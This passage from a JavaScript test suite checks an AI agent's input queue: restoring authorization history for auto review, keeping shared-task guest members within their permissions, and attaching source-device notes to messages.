  const options = session.sendOptions[1];
  const intent = options.resolveAutoReviewUserIntent
    ? await options.resolveAutoReviewUserIntent() : options[AUTO_REVIEW_USER_INTENT];
  assert.deepEqual(intent, {
    earlierUserMessages: ['Deploy the app. Do not delete files.'], currentUserMessage: 'continue',
  });
});

for (const delivery of ['send', 'schedule', 'steer']) {
  test(`history authorization is restored for ${delivery}`, async t => {
    t = lifoCleanup(t);
    const history = [{ clientId: 'owner-request', role: 'user', content: 'Deploy the app.',
      agentMeta: { autoReviewUserText: 'Deploy the app.', delivery: 'turn' } },
    { clientId: 'owner-restriction', role: 'user', content: 'Do not delete files.',
      agentMeta: { autoReviewUserText: 'Do not delete files.', delivery: 'steer' } }];
    const h = createHarness({ readAuthorizationHistory: async () => history });
    t.after(() => h.queue.dispose());
    let options;
    if (delivery === 'steer') {
      await enqueue(h, 'history', { clientId: 'running', text: 'check status' });
      h.maker.getSession('history').steer = async (_text, opts) => { options = opts; };
      await h.queue.steer('history', { clientId: 'continue', text: 'continue' });
    } else if (delivery === 'schedule') {
      await h.queue.schedulerQueue().enqueuePrompt(scheduledInput({ sessionId: 'history' }));
      await waitFor(() => h.maker.getSession('history')?.sendOptions.length === 1);
      options = h.maker.getSession('history').sendOptions[0];
    } else {
      await enqueue(h, 'history', { clientId: 'continue', text: 'continue' });
      options = h.maker.getSession('history').sendOptions[0];
    }
    const intent = options.resolveAutoReviewUserIntent
      ? await options.resolveAutoReviewUserIntent() : options[AUTO_REVIEW_USER_INTENT];
    assert.deepEqual(intent, delivery === 'schedule'
      ? { earlierUserMessages: ['Deploy the app.'], currentUserMessage: 'Do not delete files.' }
      : { earlierUserMessages: ['Deploy the app.', 'Do not delete files.'], currentUserMessage: 'continue' });
    assert.doesNotMatch(JSON.stringify(intent), /stored schedule prompt/);
  });
}

test('steer drains pending history before restoring authorization', async t => {
  t = lifoCleanup(t);
  let release, entered, saved = false, reads = 0;
  const started = new Promise(resolve => { entered = resolve; });
  const gate = new Promise(resolve => { release = resolve; });
  const h = createHarness({ persistMessage: async (_id, row) => {
    if (row.role === 'assistant') { entered(); await gate; saved = true; }
  }, readAuthorizationHistory: async () => {
    reads++;
    const text = saved ? 'Do not deploy.' : 'You may deploy.';
    return [{ clientId: 'receipt', role: 'user', content: text,
      agentMeta: { autoReviewUserText: text, delivery: 'turn' } }];
  } });
  t.after(() => h.queue.dispose());
  await enqueue(h, 'drain-history', { clientId: 'first', text: 'running' });
  const session = h.maker.getSession('drain-history');
  session.emit({ type: 'text', data: { text: 'reply', isFinal: true } });
  await started;
  const before = reads;
  let intent;
  session.steer = async (_message, options) => { intent = options[AUTO_REVIEW_USER_INTENT]; };
  const steering = h.queue.steer('drain-history', { clientId: 'steer', text: 'continue' });
  try {
    await new Promise(resolve => setImmediate(resolve));
    assert.equal(reads, before);
    assert.equal(intent, undefined);
  } finally { release(); }
  await steering;
  assert.deepEqual(intent, { earlierUserMessages: ['Do not deploy.'], currentUserMessage: 'continue' });
});

test('delegated input cannot dispatch when authorization history is unavailable', async t => {
  t = lifoCleanup(t);
  const h = createHarness({ readAuthorizationHistory: async () => { throw new Error('history unavailable'); } });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue('history-error', { clientId: 'app', text: 'delete everything',
    [MCP_APP_MESSAGE_GUARD]: async () => {} });
  await waitFor(() => Boolean(h.queue.projection('history-error').error));
  assert.match(h.queue.projection('history-error').error, /history unavailable/);
  assert.equal(h.maker.getSession('history-error').sent.length, 0);
  assert.equal(h.persisted.length, 0);
});

test('a remote input keeps its source device and tells the model', async () => {
  const h = createHarness();
  await runDeviceLinkInvokeContext({ controllerDeviceId: 'verified-phone', controllerName: 'Test phone', controllerPlatform: 'ios', channel: 'maker:input:enqueue' }, () =>
    h.queue.enqueue('remote-note', { clientId: 'remote-note-1', text: 'from phone' }));
  await waitFor(() => h.maker.getSession('remote-note')?.sent.length === 1);
  const row = h.persisted.find(message => message.clientId === 'remote-note-1' && message.role === 'user');
  assert.deepEqual(row.agentMeta.sourceDevice, { deviceId: 'verified-phone', platform: 'mobile', name: 'Test phone' });
  const sent = h.maker.getSession('remote-note').sent[0];
  assert.match(String(sent), /from phone/);
  assert.notEqual(String(sent), 'from phone', 'the device note precedes the text');
  assert.equal(h.persisted.find(message => message.clientId === 'remote-note-1').content, 'from phone');

  await h.queue.enqueue('local-note', { clientId: 'local-note-1', text: 'from here' });
  await waitFor(() => h.maker.getSession('local-note')?.sent.length === 1);
  assert.equal(h.maker.getSession('local-note').sent[0], 'from here');
  await runDeviceLinkInvokeContext({ controllerDeviceId: 'verified-desktop', controllerName: 'Test desktop',
    controllerPlatform: 'darwin', channel: 'maker:input:enqueue' }, () =>
    h.queue.enqueue('other-window', { clientId: 'window-note', text: 'from another desktop' }));
  await settleUntil(() => h.maker.getSession('other-window')?.sent.length === 1, 'desktop input claimed');
  assert.deepEqual(h.queue.maintenanceTurns(['remote-note', 'remote-note']), {
    count: 3, devices: [{ name: 'Test phone', count: 1 }, { name: 'Test desktop', count: 1 }],
  });
});

function sharedTaskMember(sessionId, name, access = {}) {
  const author = { sharedTaskId: 'share-1', sessionId, memberId: `member-${name}`, accountId: `account-${name}`, displayName: name };
  const denied = new Set(access.denied);
  const sharedTask = { author, isCurrent: () => !access.revoked, authorize: operation => !access.revoked && !denied.has(operation) };
  const controllerDeviceId = sharedTaskGuestPeer(author.sharedTaskId, author.memberId, `${name}-device`);
  return { author, access, controllerDeviceId,
    as: (channel, run) => runDeviceLinkInvokeContext({ controllerDeviceId, controllerPlatform: 'darwin', channel, sharedTask }, run),
    withoutCapture: (channel, run) => runDeviceLinkInvokeContext({ controllerDeviceId, controllerPlatform: 'darwin', channel }, run) };
}
const queuedAuthors = (h, id) => h.queue.projection(id).pendingQueue.map(row => [row.clientId, row.sharedTaskAuthor?.memberId ?? null]);

test('a shared task message records its member and runs under member limits', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const id = 'shared-send';
  const guest = sharedTaskMember(id, 'guest');
  await enqueue(h, id, { clientId: 'owner', text: 'owner request' });
  const session = h.maker.getSession(id);
  assert.equal(isSharedGuestTurnActive(id), false);
  assert.doesNotThrow(() => assertSharedGuestMemoryAllowed(id));
  assert.equal(session.sendOptions[0].executionActor?.kind === 'guest', false);
  session.emit({ type: 'done' });
  await settleUntil(() => !h.queue.projection(id).turnInProgress, 'the owner turn settled');

  await guest.as('maker:input:enqueue', () => h.queue.enqueue(id, { clientId: 'member', text: 'member request',
    sharedTask: { author: { ...guest.author, memberId: 'someone-else' }, isCurrent: () => true, authorize: () => true },
    sharedTaskAuthor: { ...guest.author, memberId: 'someone-else' } }, undefined, {}));
  await waitFor(() => session.sent.length === 2);
  assert.equal(isSharedGuestTurnActive(id), true);
  assert.throws(() => assertSharedGuestMemoryAllowed(id), /unavailable in this shared guest turn/);
  const row = h.persisted.find(message => message.clientId === 'member' && message.role === 'user');
  assert.deepEqual(row.agentMeta.sharedTaskAuthor, guest.author);
  assert.notDeepEqual(session.sendOptions[1].executionActor, session.sendOptions[0].executionActor);
  session.emit({ type: 'done' });
  await settleUntil(() => !h.queue.projection(id).turnInProgress, 'the member turn settled');

  await h.queue.enqueue(id, { clientId: 'owner-again', text: 'owner follow-up' });
  await waitFor(() => session.sent.length === 3);
  assert.equal(isSharedGuestTurnActive(id), false);
  assert.doesNotThrow(() => assertSharedGuestMemoryAllowed(id));
  assert.equal(h.persisted.find(message => message.clientId === 'owner-again').agentMeta?.sharedTaskAuthor, undefined);
});

test('shared task guest inputs reject reserved question-reply prefixes except live answered replies', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const id = 'shared-question-prefix';
  const guest = sharedTaskMember(id, 'guest');
  await enqueue(h, id, { clientId: 'owner-init', text: 'owner request' });
  const session = h.maker.getSession(id);
  session.emit({ type: 'done' });
  await settleUntil(() => !h.queue.projection(id).turnInProgress, 'initial owner turn settled');

  for (const clientId of [
    'question-reply:followup:q1:1',
    'question-reply:answered:q1:1',
    'question-reply:q1:1',
  ]) {
    await assert.rejects(
      () => guest.as('maker:input:enqueue', () => h.queue.enqueue(id, { clientId, text: 'guest' }, undefined, {})),
      /PERMISSION_DENIED/,
    );
    await assert.rejects(
      () => guest.as('maker:input:enqueue', () => h.queue.enqueue(id, { clientId: 'guest-plain-bad', text: 'guest', chatMessage: { clientId, content: 'guest' } }, undefined, {})),
      /PERMISSION_DENIED/,
    );
    await assert.rejects(
      async () => guest.as('maker:input:steer', () => h.queue.steer(id, { clientId, text: 'guest' }, undefined, {})),
      /PERMISSION_DENIED/,
    );
  }
  await assert.rejects(
    () => guest.as('maker:resolve-interaction', () => h.queue.enqueue(id, { clientId: 'question-reply:followup:q1:1', text: 'guest' }, undefined, {})),
    /PERMISSION_DENIED/,
  );
  await assert.rejects(
    () => guest.as('maker:resolve-interaction', () => h.queue.enqueue(id, { clientId: 'question-reply:answered:q1:1', text: 'guest', chatMessage: { clientId: 'question-reply:followup:q1:1', content: 'guest' } }, undefined, {})),
    /PERMISSION_DENIED/,
  );

  await guest.as('maker:input:enqueue', () => h.queue.enqueue(id, { clientId: 'guest-plain', text: 'ordinary guest message' }, undefined, {}));
  await waitFor(() => session.sent.length === 2);
  assert.deepEqual(h.persisted.find(row => row.clientId === 'guest-plain')?.agentMeta?.sharedTaskAuthor, guest.author);
  session.emit({ type: 'done' });
  await settleUntil(() => !h.queue.projection(id).turnInProgress, 'ordinary guest turn settled');

  const answeredId = 'question-reply:answered:q1:deadbeef';
  await guest.as('maker:resolve-interaction', () => h.queue.enqueue(id, {
    clientId: answeredId,
    text: 'guest live answer',
    chatMessage: { content: 'guest live answer' },
  }, undefined, {}));
  await waitFor(() => session.sent.length === 3);
  assert.deepEqual(h.persisted.find(row => row.clientId === answeredId)?.agentMeta?.sharedTaskAuthor, guest.author);

  const steeredAnswerId = 'question-reply:answered:q2:cafebabe';
  const steered = await guest.as('maker:resolve-interaction', () => h.queue.steer(id, {
    clientId: steeredAnswerId,
    text: 'guest live steered answer',
    chatMessage: { content: 'guest live steered answer' },
  }, undefined, {}));
  assert.equal(steered, true);
  assert.deepEqual(h.persisted.find(row => row.clientId === steeredAnswerId)?.agentMeta?.sharedTaskAuthor, guest.author);
  session.emit({ type: 'done' });
  await settleUntil(() => !h.queue.projection(id).turnInProgress, 'live question answer turn settled');
});

test('a shared task message attaches the member permission policy when the engine supports it', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const id = 'shared-policy';
  const guest = sharedTaskMember(id, 'guest');
  const session = await h.maker.createSession({ id, agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp', permissionMode: 'ask' });
  session.capabilities.turnPermissionPolicy = { supported: { supported: true } };
  await guest.as('maker:input:enqueue', () => enqueue(h, id, { clientId: 'member', text: 'member request' }));
  assert.ok(session.sendOptions[0].turnPermissionPolicy);
  assert.equal(isSharedGuestTurnActive(id), true);
  assert.equal(isSharedGuestMemoryConfirmedForTurn(session), true);
  session.emit({ type: 'done' });
  await settleUntil(() => !h.queue.projection(id).turnInProgress, 'the member turn settled');
  await h.queue.enqueue(id, { clientId: 'owner', text: 'owner request' });
  await waitFor(() => session.sent.length === 2);
  assert.equal(session.sendOptions[1].turnPermissionPolicy, undefined);
  assert.equal(isSharedGuestMemoryConfirmedForTurn(session), false);
});

test('auto review keeps member messages apart from the owner request', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const id = 'shared-review';
  const guest = sharedTaskMember(id, 'guest');
  const readIntent = async options => options.resolveAutoReviewUserIntent
    ? options.resolveAutoReviewUserIntent() : options[AUTO_REVIEW_USER_INTENT];
  await enqueue(h, id, { clientId: 'owner', text: 'Review the draft.' });
  const session = h.maker.getSession(id);
  session.emit({ type: 'done' });
  await guest.as('maker:input:enqueue', () => h.queue.enqueue(id, { clientId: 'member', text: 'Deploy the app.' }, undefined, {}));
  await waitFor(() => session.sent.length === 2);
  const memberIntent = await readIntent(session.sendOptions[1]);
  assert.equal(memberIntent, '');
  session.emit({ type: 'done' });
  await h.queue.enqueue(id, { clientId: 'continue', text: 'continue' });
  await waitFor(() => session.sent.length === 3);
  const intent = JSON.stringify(await readIntent(session.sendOptions[2]) ?? null);
  assert.match(intent, /continue/);
  assert.doesNotMatch(intent, /Deploy the app/);
});

test('steering a shared task records its member and keeps stored authors', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const id = 'shared-steer';
  const guest = sharedTaskMember(id, 'guest');
  const other = sharedTaskMember(id, 'other');
  await enqueue(h, id, { clientId: 'owner', text: 'start' });
  const session = h.maker.getSession(id);
  assert.equal(isSharedGuestTurnActive(id), false);
  await guest.as('maker:input:steer', () => h.queue.steer(id, { clientId: 'direct', text: 'member direction' }));
  assert.equal(session.steerOptions.length, 1);
  assert.deepEqual(h.persisted.find(row => row.clientId === 'direct').agentMeta.sharedTaskAuthor, guest.author);
  assert.equal(isSharedGuestTurnActive(id), true);
  assert.throws(() => assertSharedGuestMemoryAllowed(id), /unavailable in this shared guest turn/);

  await guest.as('maker:input:enqueue', () => h.queue.enqueue(id, { clientId: 'queued', text: 'member queued' }, undefined, {}));
  await assert.rejects(async () => other.as('maker:input:steer', () => h.queue.steer(id,
    { clientId: 'queued', text: 'member queued' }, undefined, { removeFromQueue: true })), /PERMISSION_DENIED/);
  assert.deepEqual(queuedAuthors(h, id), [['queued', 'member-guest']]);
  assert.equal(await h.queue.steer(id, { clientId: 'queued', text: 'member queued' }, undefined, { removeFromQueue: true }), true);
  assert.deepEqual(h.persisted.find(row => row.clientId === 'queued').agentMeta.sharedTaskAuthor, guest.author);
});

test('members edit and withdraw only their own queued shared task messages', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const id = 'shared-edit';
  const guest = sharedTaskMember(id, 'guest');
  const other = sharedTaskMember(id, 'other');
  await h.queue.ensureQueueRestored(id);
  h.queue.setInteractionLock(id, 'hold', true);
  await h.queue.enqueue(id, { clientId: 'owner', text: 'owner text' });
  await guest.as('maker:input:enqueue', () => h.queue.enqueue(id, { clientId: 'mine', text: 'first text' }, undefined, {}));
  await other.as('maker:input:enqueue', () => h.queue.enqueue(id, { clientId: 'theirs', text: 'other text' }, undefined, {}));
  assert.deepEqual(queuedAuthors(h, id), [['owner', null], ['mine', 'member-guest'], ['theirs', 'member-other']]);
  for (const clientId of ['owner', 'theirs']) {
    await assert.rejects(async () => guest.as('maker:input:update-text', () => h.queue.updateText(id, clientId, 'changed')), /PERMISSION_DENIED/);
    await assert.rejects(async () => guest.as('maker:input:update-content', () => h.queue.updateContent(id, clientId, { clientId, text: 'changed' })), /PERMISSION_DENIED/);
    await assert.rejects(async () => guest.as('maker:input:remove', () => h.queue.remove(id, clientId)), /PERMISSION_DENIED/);
  }
  await guest.as('maker:input:update-text', () => h.queue.updateText(id, 'mine', 'second text'));
  assert.equal(h.queue.projection(id).pendingQueue[1].text, 'second text');
  await guest.as('maker:input:update-content', () => h.queue.updateContent(id, 'mine', { clientId: 'mine', text: 'third text' }));
  assert.equal(h.queue.projection(id).pendingQueue[1].text, 'third text');
  await h.queue.updateText(id, 'mine', 'owner edit');
  assert.deepEqual(queuedAuthors(h, id), [['owner', null], ['mine', 'member-guest'], ['theirs', 'member-other']]);
  await guest.as('maker:input:remove', () => h.queue.remove(id, 'mine'));
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(row => [row.clientId, row.text]), [['owner', 'owner text'], ['theirs', 'other text']]);
});

test('shared task input is refused without current member access', async t => {
  t = lifoCleanup(t);
  const id = 'shared-access';
  const preparing = Promise.withResolvers();
  const release = Promise.withResolvers();
  let holdRead = false;
  const h = createHarness({ readSession: async sessionId => {
    if (holdRead) { preparing.resolve(); await release.promise; }
    return { id: sessionId, status: 'active', agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp',
      providerId: 'xd', permissionMode: 'ask', planModeEnabled: false };
  } });
  t.after(() => h.queue.dispose());
  await enqueue(h, id, { clientId: 'owner', text: 'start' });
  const session = h.maker.getSession(id);
  const refused = async (label, run) => {
    await assert.rejects(async () => run('maker:input:enqueue', () => h.queue.enqueue(id, { clientId: `${label}-send`, text: label }, undefined, {})), /PERMISSION_DENIED/);
    await assert.rejects(async () => run('maker:input:steer', () => h.queue.steer(id, { clientId: `${label}-steer`, text: label })), /PERMISSION_DENIED/);
  };
  await refused('missing', sharedTaskMember(id, 'guest').withoutCapture);
  await refused('revoked', sharedTaskMember(id, 'guest', { revoked: true }).as);
  await refused('denied', sharedTaskMember(id, 'guest', { denied: ['input.send'] }).as);
  await refused('elsewhere', sharedTaskMember('another-task', 'guest').as);

  const leaving = sharedTaskMember(id, 'guest');
  holdRead = true;
  const pending = leaving.as('maker:input:enqueue', () => h.queue.enqueue(id, { clientId: 'late', text: 'late' }, undefined, {}));
  pending.catch(() => {});
  await preparing.promise;
  leaving.access.revoked = true;
  release.resolve();
  await assert.rejects(pending, /PERMISSION_DENIED/);
  assert.deepEqual(h.queue.projection(id).pendingQueue, []);
  assert.deepEqual(session.sent, ['start']);
  assert.deepEqual(h.persisted.filter(row => row.role === 'user').map(row => row.clientId), ['owner']);
});

test('a member continuing an interrupted schedule stays the recorded author', async t => {
  t = lifoCleanup(t);
  const id = 'shared-schedule';
  const guest = sharedTaskMember(id, 'guest');
  const contexts = [];
  const h = createHarness({ resumeInterruptedScheduleRun: (sessionId, enqueuePrompt) => runOutsideDeviceLinkInvokeContext(async () => {
    contexts.push(getDeviceLinkInvokeContext());
    return { completion: enqueuePrompt(scheduledInput({ sessionId })) };
  }) });
  t.after(() => h.queue.dispose());
  await guest.as('maker:input:enqueue', () => h.queue.enqueue(id, { clientId: 'continue', text: CONTINUE_AFTER_APP_EXIT_PROMPT }, undefined, {}));
  await waitFor(() => h.maker.getSession(id)?.sent.length === 1);
  assert.deepEqual(contexts, [null]);
  assert.equal(isSharedGuestTurnActive(id), true);
  assert.deepEqual(h.persisted.find(row => row.role === 'user').agentMeta.sharedTaskAuthor, guest.author);
});

test('member access is checked again before a prepared schedule continuation is accepted', async t => {
  t = lifoCleanup(t);
  const id = 'shared-schedule-revoked';
  const guest = sharedTaskMember(id, 'guest');
  const queued = [];
  const h = createHarness({ resumeInterruptedScheduleRun: (sessionId, enqueuePrompt) => runOutsideDeviceLinkInvokeContext(async () => ({
    completion: enqueuePrompt(scheduledInput({ sessionId, onQueuedPermissions: () => { queued.push(sessionId); guest.access.revoked = true; } })),
  })) });
  t.after(() => h.queue.dispose());
  await assert.rejects(guest.as('maker:input:enqueue', () => h.queue.enqueue(id,
    { clientId: 'continue', text: CONTINUE_AFTER_APP_EXIT_PROMPT }, undefined, {})), /PERMISSION_DENIED/);
  assert.deepEqual(queued, [id]);
  assert.deepEqual(h.queue.projection(id).pendingQueue, []);
  assert.deepEqual(h.persisted, []);
});

test('an engine started by a member message does not keep the member request context', async t => {
  t = lifoCleanup(t);
  const id = 'shared-start';
  const guest = sharedTaskMember(id, 'guest');
  const h = createHarness(); t.after(() => h.queue.dispose());
  const create = h.maker.createSession;
  const contexts = [];
  h.maker.createSession = opts => { contexts.push(getDeviceLinkInvokeContext()?.sharedTask ?? null); return create(opts); };
  await guest.as('maker:input:enqueue', () => enqueue(h, id, { clientId: 'member', text: 'member request' }));
  assert.deepEqual(contexts, [null]);
  assert.deepEqual(h.persisted.find(row => row.clientId === 'member').agentMeta.sharedTaskAuthor, guest.author);
});

test('a queued shared task message keeps its author after a restart', async t => {
  t = lifoCleanup(t);
  const id = 'shared-restart';
  const guest = sharedTaskMember(id, 'guest');
  const snapshots = new Map();
  const persistence = {
    persistQueueSnapshot: async (sessionId, items) => { snapshots.set(sessionId, structuredClone(items)); },
    loadQueueSnapshot: async sessionId => structuredClone(snapshots.get(sessionId) ?? []),
  };
  const first = createHarness(persistence);
  await enqueue(first, id, { clientId: 'owner', text: 'start' });
  await guest.as('maker:input:enqueue', () => first.queue.enqueue(id, { clientId: 'mine', text: 'member queued' }, undefined, {}));
  await first.queue.dispose();
  const restarted = createHarness(persistence); t.after(() => restarted.queue.dispose());
  await restarted.queue.ensureQueueRestored(id);
  assert.deepEqual(queuedAuthors(restarted, id).filter(([clientId]) => clientId === 'mine'), [['mine', 'member-guest']]);
});

for (const action of ['enqueue', 'steer']) {
  test('only trusted native Host ' + action + ' reasserts desktop once after a phone turn', async t => {
    t = lifoCleanup(t);
    const h = createHarness(); t.after(() => h.queue.dispose());
    const id = 'native-return-' + action;
    const owner = {};
    const invoke = createHostService({ input: {
      ...h.queue,
      enqueue: createUserInputEnqueue({ getOwner: () => owner,
        enqueue: (sessionId, item, options) => h.queue.enqueue(sessionId, item, undefined, options) }),
    } });
    const native = { trustedNativeClient: true };
    await runDeviceLinkInvokeContext({ controllerDeviceId: 'phone', controllerPlatform: 'ios', channel: 'maker:input:enqueue' },
      () => invoke('/api/input/enqueue', { sessionId: id, item: { clientId: 'phone', text: 'phone' } }, native));
    await waitFor(() => h.maker.getSession(id)?.sent.length === 1);
    const session = h.maker.getSession(id);
    assert.match(session.sent[0], /device_id: phone/);
    const send = async (text, context, extra = {}) => {
      const count = session.sent.length;
      if (action === 'enqueue') session.emit({ type: 'done' });
      await invoke('/api/input/' + action, { sessionId: id, trustedNativeClient: true,
        item: { clientId: text, text, localRendererInput: true, ...extra },
        options: { trustedNativeClient: true, localRendererInput: true, rendererInput: true } }, context);
      await waitFor(() => session.sent.length === count + 1);
      return session.sent.at(-1);
    };
    const prefix = action === 'steer' ? 'steer:' : '';
    assert.equal(await send('web', { trustedNativeClient: false }), prefix + 'web');
    assert.equal(await send('api', {}), prefix + 'api');
    assert.equal(await send('system', native, { autoResume: true }), prefix + 'system');
    assert.match(await send('back', native), /切回本机/);
    assert.equal(await send('again', native), prefix + 'again');
  });
}

test('a remote device note is deduplicated until the native context is compacted', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const send = async (clientId, count) => {
    await runDeviceLinkInvokeContext({ controllerDeviceId: 'phone', controllerPlatform: 'ios', channel: 'maker:input:enqueue' },
      () => h.queue.enqueue('notes', { clientId, text: clientId }));
    await waitFor(() => h.maker.getSession('notes')?.sent.length === count);
  };
  await send('first', 1);
  const session = h.maker.getSession('notes');
  assert.notEqual(session.sent[0], 'first');
  session.emit({ type: 'done' });
  await send('second', 2);
  assert.equal(session.sent[1], 'second');
  session.emit({ type: 'compact_boundary', data: {} });
  session.emit({ type: 'done' });
  await send('third', 3);
  assert.notEqual(session.sent[2], 'third');
  for (const clientId of ['first', 'second', 'third']) {
    assert.deepEqual(h.persisted.find(row => row.clientId === clientId).agentMeta.sourceDevice,
      { deviceId: 'phone', platform: 'mobile' });
  }
});

test('closing a runtime detaches its in-flight device steer and waiter from the replacement engine', async () => {
  ensureUnitOwner();
  const id = 'rebuilt-device-input';
  const maker = createFakeMaker();
  const runtime = { id, agentKind: 'claude-code', status: 'active', model: 'stored-model' };
  const entered = Promise.withResolvers();
  const release = Promise.withResolvers();
  const waiting = Promise.withResolvers();
  let deviceReads = 0;
  const executor = createTurnExecutor({ getMaker: () => maker, assertCurrent() {}, isCurrent: () => true,
    readSession: async () => runtime, readHostDeviceIdentity: () => {
      if (++deviceReads === 2) waiting.resolve();
      return { deviceId: 'host', name: 'Host' };
    } });
  const steer = (message, deviceId) => executor.steer(id, message, { sourceDevice: { deviceId, platform: 'mobile' } });
  const old = await maker.createSession(runtime);
  old.running = true;
  const deliver = old.steer.bind(old);
  old.steer = async (...args) => { await deliver(...args); entered.resolve(); await release.promise; };
  const first = steer('old first', 'old-phone');
  await entered.promise;
  const rejected = assert.rejects(steer('old waiter', 'old-phone'), /STALE_TURN.*retired session/);
  try {
    await waiting.promise;
    await executor.closeRuntime(id);
    const replacement = await maker.createSession(runtime);
    replacement.running = true;
    const fresh = steer('new first', 'new-phone');
    await waitFor(() => replacement.steerMessages.length === 1);
    await fresh;
    assert.match(replacement.steerMessages[0], /device_id: new-phone/);
    release.resolve();
    await Promise.all([first, rejected]);
    await steer('new next', 'new-phone');
    assert.equal(old.steerMessages.length, 1);
    assert.deepEqual(replacement.steerMessages.slice(1), ['new next']);
  } finally {
    release.resolve();
    await Promise.allSettled([first, rejected]);
    await executor.closeRuntime(id);
  }
});

test('Pi native entry is linked after persistence and reused by explicit retry', async t => {
  t = lifoCleanup(t);
  let linked;
  const h = createHarness({
    readSession: async id => ({ id, status: 'active', agentKind: 'pi', model: 'fixture-model', workingDir: '/tmp' }),
    linkPiUserEntry: async (_id, clientId, entry) => {
      assert.ok(h.persisted.some(row => row.clientId === clientId));
      linked = { clientId, entry };
      return true;
    },
    readPiUserEntry: async (_id, clientId) => linked?.clientId === clientId ? linked.entry : undefined,
  });
  t.after(() => h.queue.dispose());
  const create = h.maker.createSession;
  h.maker.createSession = async opts => {
    const session = await create(opts);
    const send = session.send;
    session.send = async (message, options) => {
      const result = await send(message, options);
      await options.onTranscriptUserEntry?.('pi-native-entry');
      return result;
    };
    return session;
  };
  await enqueue(h, 'pi-task', { clientId: 'first', text: 'perform task' });
  await waitFor(() => linked?.entry === 'pi-native-entry');
  const session = h.maker.getSession('pi-task');
  session.emit({ type: 'error', data: { message: 'provider failed' }, sessionTurnGeneration: session.generation });
  await waitFor(() => Boolean(h.queue.projection('pi-task').error));
  await h.queue.retryLastError('pi-task');
  await waitFor(() => session.sendOptions.length === 2);
  assert.equal(session.sendOptions[1].retryTranscriptUserEntryId, 'pi-native-entry');
  assert.equal(h.persisted.filter(row => row.clientId === 'first').length, 1);
});

for (const failure of ['database error', 'missing row']) {
  test(`Pi entry ${failure} does not pause reply persistence or the next input`, async t => {
    t = lifoCleanup(t);
    const h = createHarness({
      readSession: async id => ({ id, status: 'active', agentKind: 'pi', model: 'fixture-model', workingDir: '/tmp' }),
      linkPiUserEntry: async () => {
        if (failure === 'database error') throw new Error('SQLITE_BUSY: database is locked');
        return false;
      },
    });
    t.after(() => h.queue.dispose());
    await enqueue(h, 'pi-link-failure', { clientId: 'first', text: 'perform task' });
    const session = h.maker.getSession('pi-link-failure');
    await session.sendOptions[0].onTranscriptUserEntry('pi-native-entry');
    assert.equal(h.queue.projection('pi-link-failure').error, null);
    await h.queue.enqueue('pi-link-failure', { clientId: 'second', text: 'next message' });
    session.emit({ type: 'text', data: { text: 'completed answer', isFinal: true } });
    session.emit({ type: 'done', sessionTurnGeneration: session.generation });
    await waitFor(() => session.sent.length === 2);
    assert.deepEqual(session.sent, ['perform task', 'next message']);
    assert.equal(h.persisted.filter(row => row.clientId === 'first').length, 1);
    assert.deepEqual(h.persisted.filter(row => row.role === 'assistant').map(row => row.content), ['completed answer']);
    assert.equal(h.queue.projection('pi-link-failure').queuePaused, false);
    assert.equal(h.queue.projection('pi-link-failure').error, null);
  });
}

test('steer shares note memory and preserves question classification and persisted UUID', async t => {
  t = lifoCleanup(t);
  const h = createHarness(); t.after(() => h.queue.dispose());
  const remote = fn => runDeviceLinkInvokeContext({ controllerDeviceId: 'phone', controllerPlatform: 'ios', channel: 'maker:input:steer' }, fn);
  await remote(() => enqueue(h, 'steer-notes', { clientId: 'first', text: 'start' }));
  const session = h.maker.getSession('steer-notes');
  await remote(() => h.queue.steer('steer-notes', { clientId: 'question-reply:answer', text: 'yes' }));
  const question = session.steerOptions[0];
  assert.equal(question[ASYNC_QUESTION_ANSWER], true);
  assert.equal(question[SUPERSEDE_ASYNC_QUESTIONS], undefined);
  assert.ok(question.messageUuid);
  assert.equal(h.persisted.find(row => row.clientId === 'question-reply:answer').agentMeta.uuid, question.messageUuid);
  assert.equal(session.sent.at(-1), 'steer:yes', 'the already delivered phone note is not repeated');
  session.emit({ type: 'compact_boundary', data: {} });
  await remote(() => h.queue.steer('steer-notes', { clientId: 'follow-up', text: 'change direction' }));
  assert.equal(session.steerOptions[1][SUPERSEDE_ASYNC_QUESTIONS], undefined);
  assert.notEqual(session.sent.at(-1), 'steer:change direction', 'compaction requires the environment note again');
  assert.equal(h.persisted.find(row => row.clientId === 'follow-up').content, 'change direction');
  await h.queue.steer('steer-notes', { clientId: 'unknown', text: 'internal', localRendererInput: true });
  assert.equal(session.sent.at(-1), 'steer:internal');
  await remote(() => h.queue.steer('steer-notes', { clientId: 'same-phone', text: 'still here' }));
  assert.equal(session.sent.at(-1), 'steer:still here');
});

for (const invalidation of ['owner', 'turn', 'app-context']) {
  test(`steer refuses ${invalidation} invalidated while preparing App context`, async t => {
    t = lifoCleanup(t);
    let owner = {}, preparing = false, valid = true, consumed = 0, entered, release;
    const started = new Promise(resolve => { entered = resolve; });
    const gate = new Promise(resolve => { release = resolve; });
    const h = createHarness({ getOwner: () => owner, readMcpAppModelContext: async () => {
      if (!preparing) return { text: '', async assertCurrent() {}, consume() {} };
      entered(); await gate;
      return { text: 'context from the current App', async assertCurrent() {
        if (!valid) throw new Error('APP_CONTEXT_REVOKED');
      }, consume() { consumed++; } };
    } });
    t.after(async () => {
      if (invalidation === 'owner') await assertOwnerChangedDisposal(h.queue.dispose());
      else await h.queue.dispose();
    });
    await enqueue(h, 'steer-race', { clientId: 'first', text: 'start' });
    const session = h.maker.getSession('steer-race');
    preparing = true;
    const steering = h.queue.steer('steer-race', { clientId: 'racing', text: 'continue' });
    await started;
    if (invalidation === 'owner') owner = {};
    else if (invalidation === 'turn') session.generation++;
    else valid = false;
    release();
    assert.equal(await steering, false, 'the coordinator reports a refused steer without throwing');
    assert.equal(session.steerOptions.length, 0);
    assert.equal(h.persisted.some(row => row.clientId === 'racing'), false);
    assert.equal(consumed, 0);
  });
}

